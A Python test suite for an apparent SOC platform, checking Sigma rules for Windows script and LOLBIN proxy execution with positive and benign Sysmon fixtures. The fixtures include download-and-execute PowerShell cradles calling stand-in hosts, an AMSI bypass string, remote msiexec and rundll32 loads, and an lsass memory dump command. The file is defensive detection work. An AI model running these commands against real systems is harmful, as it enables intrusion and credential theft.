"""
AutoSOC Day 39 Calibration & Verification Suite — Curated Sigma Batch 1 (T1059 & T1218)

Tests every curated Day 39 Windows execution (T1059.*) and LOLBIN proxy execution
(T1218.*) Sigma rule against real `DeterministicEventNormalizer` (Sysmon EventID 1)
-> `DeterministicFeatureExtractor` -> `SigmaDetectionEngine` & `DetectionResultPipelineService`:
  - YAML validity, RFC-4122 UUID uniqueness, metadata/MITRE completeness, size/depth bounds
  - Strict rule count, duplicate-ID, and `max_rules` enforcement via Day 38 secure loader
  - Positive match & benign-negative calibration fixtures for all 12 new rules
  - Zero cross-rule / Day 36 baseline collision regressions
  - Sync vs async evaluation parity and non-duplicative `rule_metadata` vs `explanation_data`
  - Incomplete/malformed feature snapshot handling and disabled-by-default runtime guard
"""

import asyncio
import copy
import inspect
import json
from pathlib import Path
import re
import sys
from typing import Any, Dict, List, Tuple
from uuid import uuid4

import pytest
import yaml

BACKEND_ROOT = Path(__file__).resolve().parents[1]
if str(BACKEND_ROOT) not in sys.path:
    sys.path.insert(0, str(BACKEND_ROOT))

from app.core.config import Settings  # noqa: E402
from app.detection.contracts import MAX_RULE_ID_LENGTH, _RULE_ID_PATTERN  # noqa: E402
from app.detection.result_service import (  # noqa: E402
    DetectionResultPipelineService,
    to_detection_result_dto,
)
from app.detection.results_repository import validate_detection_result_record_payloads  # noqa: E402
from app.detection.sigma_config import (  # noqa: E402
    DEFAULT_RULES_DIR,
    DEFAULT_TRUSTED_ROOT,
    SigmaConfig,
)
from app.detection.sigma_engine import (  # noqa: E402
    SigmaDetectionEngine,
    sigma_result_to_detection_candidate,
)
from app.detection.sigma_factory import (  # noqa: E402
    SigmaStrictLoadError,
    create_sigma_engine_bundle,
    resolve_runtime_detection_hook,
)
from app.detection.sigma_pipeline import (  # noqa: E402
    MAX_SIGMA_YAML_BYTES,
    load_sigma_rules_from_directory,
)
from app.events.features import DeterministicFeatureExtractor  # noqa: E402
from app.events.ingestion_service import IngestionService  # noqa: E402
from app.events.kafka_bridge import KafkaIngestionBridge, kafka_ingestion_bridge  # noqa: E402
from app.events.models import NormalizedEvent  # noqa: E402
from app.events.normalizer import DeterministicEventNormalizer  # noqa: E402
from app.events.validation import compute_raw_hash  # noqa: E402
from tests.test_day36_detection_results_foundation import (  # noqa: E402
    InMemoryDetectionResultsSession,
)

_NORMALIZER = DeterministicEventNormalizer()
_RFC4122_UUID_RE = re.compile(
    r"^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$"
)

_BASELINE_DAY38_RULE_IDS = frozenset(
    {
        "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1001",
        "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1002",
        "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1003",
        "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1004",
        "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1005",
        "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d2001",
        "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d2002",
        "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d2003",
        "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d2004",
    }
)

_DAY39_RULE_EXPECTED: Dict[str, Tuple[str, int, str]] = {
    # rule_id: (technique_id, expected_severity, filename)
    "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d3001": ("T1059.001", 4, "win_powershell_download_cradle_execution.yml"),
    "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d3002": ("T1059.001", 4, "win_powershell_amsi_bypass_or_hidden_exec.yml"),
    "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d3003": ("T1059.001", 3, "win_powershell_script_from_staging_dir.yml"),
    "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d3004": ("T1059.003", 3, "win_cmd_suspicious_interpreter_patterns.yml"),
    "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d3005": ("T1059.005", 4, "win_vbscript_wscript_cscript_suspicious_exec.yml"),
    "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d3006": ("T1059.007", 4, "win_jscript_suspicious_execution.yml"),
    "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d3007": ("T1218.001", 4, "win_lolbin_hh_chm_execution.yml"),
    "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d3008": ("T1218.003", 4, "win_lolbin_cmstp_inf_execution.yml"),
    "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d3009": ("T1218.004", 4, "win_lolbin_installutil_bypass.yml"),
    "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d3010": ("T1218.007", 4, "win_lolbin_msiexec_remote_package.yml"),
    "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d3011": ("T1218.009", 4, "win_lolbin_regasm_regsvcs_proxy.yml"),
    "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d3012": ("T1218.011", 4, "win_lolbin_rundll32_suspicious_export.yml"),
}


def _xml_escape(text: str) -> str:
    return (
        text.replace("&", "&amp;")
        .replace("<", "&lt;")
        .replace(">", "&gt;")
        .replace("'", "&apos;")
        .replace('"', "&quot;")
    )


def _normalize_sysmon_proc(
    image: str,
    command_line: str,
    parent_image: str = r"C:\Windows\explorer.exe",
) -> Dict[str, Any]:
    raw_xml = (
        "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>"
        "<System><Provider Name='Microsoft-Windows-Sysmon'/>"
        "<EventID>1</EventID><EventRecordID>3901</EventRecordID>"
        "<TimeCreated SystemTime='2026-12-05T07:20:00.000Z'/>"
        "<Computer>wkst-day39.corp.local</Computer></System>"
        "<EventData>"
        "<Data Name='User'>CORP\\alice</Data>"
        f"<Data Name='Image'>{_xml_escape(image)}</Data>"
        f"<Data Name='CommandLine'>{_xml_escape(command_line)}</Data>"
        f"<Data Name='ParentImage'>{_xml_escape(parent_image)}</Data>"
        "<Data Name='ProcessId'>6120</Data>"
        "<Data Name='ParentProcessId'>1400</Data>"
        f"<Data Name='Hashes'>SHA256={'c' * 64}</Data>"
        "</EventData></Event>"
    )
    envelope = {
        "ingestion_id": str(uuid4()),
        "source_type": "sysmon",
        "sensor_id": "sensor-day39-01",
        "ingest_time": "2026-12-05T07:20:05.000Z",
        "raw_hash": compute_raw_hash(raw_xml),
        "raw_payload": raw_xml,
    }
    res = _NORMALIZER.normalize_envelope(envelope)
    assert res.event is not None, f"Normalization failed: {res.issues}"
    dumped = res.event.model_dump()
    dumped["normalization_status"] = res.normalization_status.value
    return dumped


def test_day39_yaml_validity_uuid_uniqueness_and_secure_bounds(tmp_path: Path) -> None:
    report = load_sigma_rules_from_directory(
        DEFAULT_RULES_DIR,
        trusted_root=DEFAULT_TRUSTED_ROOT,
    )
    assert report.issues == ()
    assert report.loaded_count >= 21
    assert len(set(report.rule_ids)) == report.loaded_count

    rule_ids = set(report.rule_ids)
    assert _BASELINE_DAY38_RULE_IDS.issubset(rule_ids)
    assert set(_DAY39_RULE_EXPECTED.keys()).issubset(rule_ids)

    # Second deterministic load must preserve identical rule hashes and order
    report_repeat = load_sigma_rules_from_directory(
        DEFAULT_RULES_DIR,
        trusted_root=DEFAULT_TRUSTED_ROOT,
    )
    assert [r.metadata.rule_hash for r in report.rules] == [
        r.metadata.rule_hash for r in report_repeat.rules
    ]

    # Strict bundle initialization succeeds cleanly across all loaded rules
    enabled_settings = Settings(
        _env_file=None,
        SIGMA_DETECTION_ENABLED=True,
        SIGMA_FAIL_ON_INVALID_RULES=True,
    )
    bundle = create_sigma_engine_bundle(enabled_settings)
    assert bundle.enabled is True
    assert bundle.loaded_rule_count == report.loaded_count
    assert bundle.issue_count == 0

    for loaded in report.rules:
        meta = loaded.metadata
        assert _RFC4122_UUID_RE.fullmatch(meta.rule_id)
        assert len(meta.rule_id) <= MAX_RULE_ID_LENGTH
        assert _RULE_ID_PATTERN.fullmatch(meta.rule_id)
        assert meta.title and meta.description
        assert meta.status == "experimental"
        assert 1 <= meta.severity <= 5
        assert meta.rule_hash.startswith("sha256:")
        assert meta.mitre_techniques and meta.mitre_tactics
        assert meta.source_path is not None

        raw_path = DEFAULT_RULES_DIR / meta.source_path
        raw_bytes = raw_path.read_bytes()
        assert len(raw_bytes) <= MAX_SIGMA_YAML_BYTES
        parsed_yaml = yaml.safe_load(raw_bytes.decode("utf-8"))
        assert isinstance(parsed_yaml, dict)
        assert parsed_yaml.get("falsepositives")

    for rule_id, (tech_id, sev, fname) in _DAY39_RULE_EXPECTED.items():
        loaded = next(r for r in report.rules if r.metadata.rule_id == rule_id)
        assert loaded.metadata.source_path == fname
        assert loaded.metadata.severity == sev
        assert tech_id in loaded.metadata.mitre_techniques
        assert loaded.metadata.logsource.product == "windows"
        assert loaded.metadata.logsource.category == "process_creation"
        assert loaded.metadata.target_event_types == ("process.create",)

    # Duplicate UUID detection and max_rules bounds remain strictly enforced
    dup_dir = tmp_path / "dup_rules"
    dup_dir.mkdir()
    sample_file = DEFAULT_RULES_DIR / "win_powershell_download_cradle_execution.yml"
    content = sample_file.read_text(encoding="utf-8")
    (dup_dir / "a.yml").write_text(content, encoding="utf-8")
    (dup_dir / "b.yml").write_text(content, encoding="utf-8")
    dup_report = load_sigma_rules_from_directory(dup_dir, trusted_root=tmp_path)
    assert dup_report.loaded_count == 1
    assert any(
        i.error_type == "parse_error" and "Duplicate Sigma rule_id" in i.message
        for i in dup_report.issues
    )
    with pytest.raises(SigmaStrictLoadError):
        create_sigma_engine_bundle(
            config=SigmaConfig(
                enabled=True,
                trusted_root=tmp_path,
                rules_dir=dup_dir,
                fail_on_invalid_rules=True,
            )
        )

    capped_eng, capped_rep = SigmaDetectionEngine.from_directory(max_rules=10)
    assert len(capped_eng.rules) == 10
    assert any(i.error_type == "rule_limit_exceeded" for i in capped_rep.issues)


_T1059_CASES: List[Tuple[str, str, List[Tuple[str, str]], List[Tuple[str, str]]]] = [
    (
        "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d3001",
        "T1059.001",
        [
            (
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "powershell.exe -NoP -Command \"IEX (New-Object Net.WebClient).DownloadString('http://evil.invalid/payload.ps1')\"",
            ),
            (
                r"C:\Program Files\PowerShell\7\pwsh.exe",
                "pwsh.exe -Command \"irm https://cdn.bad.invalid/stage.ps1 | Invoke-Expression\"",
            ),
        ],
        [
            (
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "powershell.exe -NoProfile -Command Get-Service",
            ),
            (
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "powershell.exe -Command \"Invoke-WebRequest https://intranet.corp.local/report.html -OutFile C:\\Reports\\rep.html\"",
            ),
        ],
    ),
    (
        "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d3002",
        "T1059.001",
        [
            (
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "powershell.exe -Command \"[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')\"",
            ),
            (
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "powershell.exe -w hidden -ep bypass -Command \"Invoke-Expression (Get-Content C:\\Users\\Public\\p.txt)\"",
            ),
        ],
        [
            (
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "powershell.exe -ExecutionPolicy Bypass -File \"C:\\Program Files\\CorpOps\\PatchCheck.ps1\"",
            ),
            (
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "powershell.exe -WindowStyle Hidden -Command Get-Date",
            ),
        ],
    ),
    (
        "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d3003",
        "T1059.001",
        [
            (
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "powershell.exe -NoP -File C:\\Users\\Public\\dropper.ps1",
            ),
            (
                r"C:\Program Files\PowerShell\7\pwsh.exe",
                "pwsh.exe C:\\Users\\alice\\AppData\\Local\\Temp\\helper.psm1",
            ),
        ],
        [
            (
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "powershell.exe -File \"C:\\Program Files\\Ops\\NightlyAudit.ps1\"",
            ),
            (
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "powershell.exe -NoProfile -Command Get-Process",
            ),
        ],
    ),
    (
        "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d3004",
        "T1059.003",
        [
            (
                r"C:\Windows\System32\cmd.exe",
                "cmd.exe /c powershell -c whoami > C:\\Users\\Public\\out.txt",
            ),
            (
                r"C:\Windows\System32\cmd.exe",
                "cmd.exe /v:on /c \"set c=who&& !c!ami\"",
            ),
        ],
        [
            (r"C:\Windows\System32\cmd.exe", "cmd.exe /c whoami"),
            (r"C:\Windows\System32\cmd.exe", "cmd.exe /c dir C:\\Users\\alice"),
        ],
    ),
    (
        "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d3005",
        "T1059.005",
        [
            (r"C:\Windows\System32\wscript.exe", "wscript.exe C:\\Users\\Public\\invoice.vbs"),
            (r"C:\Windows\System32\cscript.exe", "cscript.exe //B //E:vbscript C:\\Tools\\runner.txt"),
        ],
        [
            (r"C:\Windows\System32\cscript.exe", "cscript.exe C:\\Windows\\System32\\slmgr.vbs /dli"),
            (r"C:\Windows\System32\wscript.exe", "wscript.exe \"C:\\Program Files\\Corp\\login.vbs\""),
        ],
    ),
    (
        "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d3006",
        "T1059.007",
        [
            (
                r"C:\Windows\System32\wscript.exe",
                "wscript.exe C:\\Users\\alice\\AppData\\Local\\Temp\\payload.jse",
            ),
            (
                r"C:\Windows\System32\cscript.exe",
                "cscript.exe //E:jscript C:\\ProgramData\\runner.dat",
            ),
        ],
        [
            (r"C:\Windows\System32\cscript.exe", "cscript.exe \"C:\\Program Files\\BuildTools\\helper.js\""),
            (r"C:\Windows\System32\cscript.exe", "cscript.exe C:\\Windows\\System32\\winrm.vbs get winrm/config"),
        ],
    ),
]


@pytest.mark.parametrize(
    "rule_id,expected_tech,positives,negatives",
    _T1059_CASES,
    ids=[c[0][-4:] for c in _T1059_CASES],
)
def test_day39_t1059_rules_positive_and_benign_negative_matrix(
    rule_id: str,
    expected_tech: str,
    positives: List[Tuple[str, str]],
    negatives: List[Tuple[str, str]],
) -> None:
    engine, report = SigmaDetectionEngine.from_directory()
    assert report.issues == ()

    for image, cmd in positives:
        ev = _normalize_sysmon_proc(image, cmd)
        out = engine.evaluate_event_outcome(ev)
        assert out.eligible is True
        assert out.rule_errors == []
        matched = [r for r in out.results if r.detector_id == rule_id]
        assert len(matched) == 1, f"Expected {rule_id} to match {cmd}"
        assert expected_tech in matched[0].mitre_techniques
        assert matched[0].features_snapshot if hasattr(matched[0], "features_snapshot") else matched[0].feature_snapshot

    for image, cmd in negatives:
        ev = _normalize_sysmon_proc(image, cmd)
        out = engine.evaluate_event_outcome(ev)
        assert out.eligible is True
        assert out.rule_errors == []
        assert not any(
            r.detector_id == rule_id for r in out.results
        ), f"Unexpected false positive of {rule_id} on benign {cmd}"


_T1218_CASES: List[Tuple[str, str, List[Tuple[str, str]], List[Tuple[str, str]]]] = [
    (
        "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d3007",
        "T1218.001",
        [
            (r"C:\Windows\System32\hh.exe", "hh.exe http://evil.invalid/help.chm"),
            (r"C:\Windows\System32\hh.exe", "hh.exe C:\\Users\\Public\\payload.chm"),
        ],
        [
            (r"C:\Windows\System32\hh.exe", "hh.exe C:\\Windows\\Help\\mui\\0409\\mmc.chm"),
            (r"C:\Windows\System32\hh.exe", "hh.exe \"C:\\Program Files\\Vendor\\manual.chm\""),
        ],
    ),
    (
        "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d3008",
        "T1218.003",
        [
            (r"C:\Windows\System32\cmstp.exe", "cmstp.exe /ni /s C:\\Temp\\evil.inf"),
            (r"C:\Windows\System32\cmstp.exe", "cmstp.exe /au \\\\evil.invalid\\share\\profile.inf"),
        ],
        [
            (r"C:\Windows\System32\cmstp.exe", "cmstp.exe /?"),
            (r"C:\Windows\System32\cmstp.exe", "cmstp.exe \"C:\\CorpVPN\\corp.cmp\""),
        ],
    ),
    (
        "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d3009",
        "T1218.004",
        [
            (
                r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe",
                "InstallUtil.exe /logfile= /LogToConsole=false /U C:\\Users\\Public\\bypass.dll",
            ),
            (
                r"C:\Windows\Microsoft.NET\Framework\v4.0.30319\InstallUtil.exe",
                "InstallUtil.exe /u C:\\Temp\\implant.exe",
            ),
        ],
        [
            (
                r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe",
                "InstallUtil.exe \"C:\\Program Files\\VendorSvc\\ServiceHost.exe\"",
            ),
            (
                r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe",
                "InstallUtil.exe /ShowCallStack \"C:\\Program Files\\App\\Svc.exe\"",
            ),
        ],
    ),
    (
        "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d3010",
        "T1218.007",
        [
            (r"C:\Windows\System32\msiexec.exe", "msiexec.exe /q /i http://evil.invalid/agent.msi"),
            (r"C:\Windows\System32\msiexec.exe", "msiexec.exe /i \\\\198.51.100.44\\pub\\pkg.msi /qn"),
        ],
        [
            (
                r"C:\Windows\System32\msiexec.exe",
                "msiexec.exe /i \"C:\\Program Files\\Vendor\\installer.msi\" /qn",
            ),
            (
                r"C:\Windows\System32\msiexec.exe",
                "msiexec.exe /x {12345678-1234-1234-1234-123456789012} /qn",
            ),
        ],
    ),
    (
        "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d3011",
        "T1218.009",
        [
            (
                r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\regasm.exe",
                "regasm.exe /U C:\\Users\\Public\\evil.dll",
            ),
            (
                r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\regsvcs.exe",
                "regsvcs.exe C:\\Users\\alice\\AppData\\Local\\Temp\\comhost.dll",
            ),
        ],
        [
            (
                r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\regasm.exe",
                "regasm.exe \"C:\\Program Files\\CorpPlugin\\Plugin.dll\" /codebase",
            ),
            (
                r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\regsvcs.exe",
                "regsvcs.exe \"C:\\Program Files (x86)\\Corp\\ComSvc.dll\"",
            ),
        ],
    ),
    (
        "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d3012",
        "T1218.011",
        [
            (
                r"C:\Windows\System32\rundll32.exe",
                "rundll32.exe url.dll,FileProtocolHandler http://evil.invalid/stage.hta",
            ),
            (
                r"C:\Windows\System32\rundll32.exe",
                "rundll32.exe C:\\Users\\Public\\implant.dll,DllMain",
            ),
        ],
        [
            (r"C:\Windows\System32\rundll32.exe", "rundll32.exe shell32.dll,Control_RunDLL timedate.cpl"),
            (r"C:\Windows\System32\rundll32.exe", "rundll32.exe user32.dll,LockWorkStation"),
            (
                r"C:\Windows\System32\rundll32.exe",
                "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 640 C:\\Temp\\lsass.dmp full",
            ),
        ],
    ),
]


@pytest.mark.parametrize(
    "rule_id,expected_tech,positives,negatives",
    _T1218_CASES,
    ids=[c[0][-4:] for c in _T1218_CASES],
)
def test_day39_t1218_rules_positive_and_benign_negative_matrix(
    rule_id: str,
    expected_tech: str,
    positives: List[Tuple[str, str]],
    negatives: List[Tuple[str, str]],
) -> None:
    engine, report = SigmaDetectionEngine.from_directory()
    assert report.issues == ()

    for image, cmd in positives:
        ev = _normalize_sysmon_proc(image, cmd)
        out = engine.evaluate_event_outcome(ev)
        assert out.eligible is True
        assert out.rule_errors == []
        matched = [r for r in out.results if r.detector_id == rule_id]
        assert len(matched) == 1, f"Expected {rule_id} to match {cmd}"
        assert expected_tech in matched[0].mitre_techniques

    for image, cmd in negatives:
        ev = _normalize_sysmon_proc(image, cmd)
        out = engine.evaluate_event_outcome(ev)
        assert out.eligible is True
        assert out.rule_errors == []
        assert not any(
            r.detector_id == rule_id for r in out.results
        ), f"Unexpected false positive of {rule_id} on benign {cmd}"


def test_day39_sync_async_parity_metadata_and_feature_completeness() -> None:
    extractor = DeterministicFeatureExtractor()
    engine, report = SigmaDetectionEngine.from_directory()
    assert report.issues == () and len(engine.rules) >= 21 and len(engine.rules) == report.loaded_count
    pipeline_svc = DetectionResultPipelineService(
        feature_extractor=extractor,
        detector=engine,
    )

    sample_events = [
        (_normalize_sysmon_proc(image, cmd), rule_id)
        for rule_id, _, pos_list, _ in (*_T1059_CASES, *_T1218_CASES)
        for image, cmd in pos_list[:1]
    ]

    async def _run() -> None:
        sess = InMemoryDetectionResultsSession()
        for idx, (ev, rule_id) in enumerate(sample_events):
            feats = extractor.extract_features(ev)
            sync_out = engine.evaluate_event_outcome(ev, features=feats)
            async_out = await engine.evaluate_event_outcome_async(ev, features=feats)
            proto_list = await engine.evaluate(ev, feats)

            sync_match = next(r for r in sync_out.results if r.detector_id == rule_id)
            async_match = next(r for r in async_out.results if r.detector_id == rule_id)
            proto_match = next(p for p in proto_list if p["detector_id"] == rule_id)

            assert sync_match.rule_metadata == async_match.rule_metadata == proto_match["rule_metadata"]
            assert sync_match.explanation_data == async_match.explanation_data == proto_match["explanation_data"]
            assert sync_match.evidence == async_match.evidence
            assert sync_match.severity == async_match.severity == proto_match["severity"]
            assert sync_match.confidence == 1.0 == proto_match["confidence"]
            assert sync_match.mitre_techniques == async_match.mitre_techniques
            assert set(sync_match.feature_snapshot.keys()) == {
                "categorical",
                "network",
                "process",
                "file",
                "dns",
                "temporal",
            }
            assert "behavioral" not in sync_match.feature_snapshot
            assert "time_since_last_event_from_host" not in sync_match.feature_snapshot["temporal"]
            assert set(sync_match.explanation_data.keys()) == {
                "rule_title",
                "matched_fields",
                "indicator_count",
            }
            assert "rule_hash" not in sync_match.explanation_data

            # Incomplete / corrupted feature snapshot must recover safely without breaking detection
            incomplete_feats = copy.deepcopy(feats)
            del incomplete_feats["temporal"]
            recovered_out = engine.evaluate_event_outcome(ev, features=incomplete_feats)
            assert any(r.detector_id == rule_id for r in recovered_out.results)
            assert any(err.rule_id == "feature_snapshot" for err in recovered_out.rule_errors)

            # Persist through DJ's DetectionResultPipelineService & verify Migration 009 JSON/size validation
            norm_row = NormalizedEvent(
                id=100 + idx,
                raw_envelope_id=100 + idx,
                event_id=ev["event_id"],
                ingestion_id=ev["ingestion_id"],
                event_timestamp=ev["timestamp"],
                source_type="sysmon",
                sensor_id="sensor-day39-01",
                event_category="process",
                event_type="process.create",
                host=ev["host"],
                user_name=ev["user"],
                process=ev["process"],
                command_line=ev["command_line"],
                severity=ev["severity"],
                event_metadata=ev["metadata"],
                normalization_status="normalized",
            )
            persist_summary = await pipeline_svc.process_normalized_event(sess, norm_row)
            assert persist_summary["status"] == "persisted"
            rec = next(
                r
                for r in sess.detection_result_rows
                if r.source_event_id == ev["event_id"] and r.detector_id == rule_id
            )
            validate_detection_result_record_payloads(rec)
            dto = to_detection_result_dto(rec)
            cand = sigma_result_to_detection_candidate(dto, norm_row)
            assert cand.rule_id == rule_id

        # Non-activation & disabled-by-default runtime invariants remain untouched
        default_settings = Settings(_env_file=None)
        assert default_settings.SIGMA_DETECTION_ENABLED is False
        assert resolve_runtime_detection_hook(default_settings) is None
        assert inspect.signature(IngestionService.ingest_envelope).parameters["detection_hook"].default is None
        assert inspect.signature(KafkaIngestionBridge.__init__).parameters["detection_hook"].default is None
        assert kafka_ingestion_bridge._detection_hook is None

    asyncio.run(_run())
